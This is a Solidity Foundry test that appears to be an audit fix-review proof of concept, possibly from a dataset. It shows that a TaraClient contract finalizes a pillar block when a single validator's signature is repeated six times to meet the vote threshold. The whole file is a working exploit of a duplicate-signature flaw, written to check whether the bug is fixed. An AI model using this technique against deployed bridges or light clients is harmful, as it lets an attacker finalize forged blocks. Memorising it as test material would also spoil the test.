// SPDX-License-Identifier: UNLICENSED
// fixreview PoC for TOB-TARA-4 (dev set). Passes while the issue is exploitable.
pragma solidity ^0.8.17;

import {Test} from "forge-std/Test.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {TaraClient} from "../../src/eth/TaraClient.sol";
import {PillarBlock, CompactSignature} from "../../src/lib/PillarBlock.sol";

contract FixReviewPoC is Test {
    TaraClient client;
    uint256 constant INTERVAL = 100;
    uint256 constant N = 10; // validators, weight 20 each -> total 200, threshold 101

    function pk(uint256 i) internal pure returns (uint256) {
        return uint256(keccak256(abi.encodePacked(i + 1)));
    }

    function setUp() public {
        client = TaraClient(address(new ERC1967Proxy(address(new TaraClient()), abi.encodeCall(TaraClient.initialize, (INTERVAL)))));
        PillarBlock.VoteCountChange[] memory initial = new PillarBlock.VoteCountChange[](N);
        for (uint256 i = 0; i < N; i++) {
            initial[i] = PillarBlock.VoteCountChange(vm.addr(pk(i)), 20);
        }
        PillarBlock.WithChanges[] memory g = new PillarBlock.WithChanges[](1);
        g[0] = PillarBlock.WithChanges(PillarBlock.FinalizationData(1, bytes32(0), bytes32(0), bytes32(0), 0), initial);
        client.finalizeBlocks(g, new CompactSignature[](0)); // genesis: no signature check
    }

    function test_exploit() public {
        PillarBlock.WithChanges[] memory b = new PillarBlock.WithChanges[](1);
        b[0] = PillarBlock.WithChanges(
            PillarBlock.FinalizationData(1 + INTERVAL, bytes32(uint256(0xbad)), client.getFinalized().blockHash, bytes32(uint256(0xbeef)), 0),
            new PillarBlock.VoteCountChange[](0)
        );
        bytes32 h = PillarBlock.getVoteHash(b[0].block.period, PillarBlock.getHash(b[0]));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk(0), h); // ONE validator (weight 20) signs
        if (v >= 27) v -= 27;
        CompactSignature memory sig = CompactSignature(r, (bytes32(uint256(v)) << 255) | s);
        CompactSignature[] memory sigs = new CompactSignature[](6); // 6 x 20 = 120 >= 101
        for (uint256 i = 0; i < 6; i++) sigs[i] = sig;
        client.finalizeBlocks(b, sigs);
        assertEq(client.getFinalized().block.period, 1 + INTERVAL, "FIXREVIEW_ASSERT: block finalized with one validator's duplicated signature");
    }
}
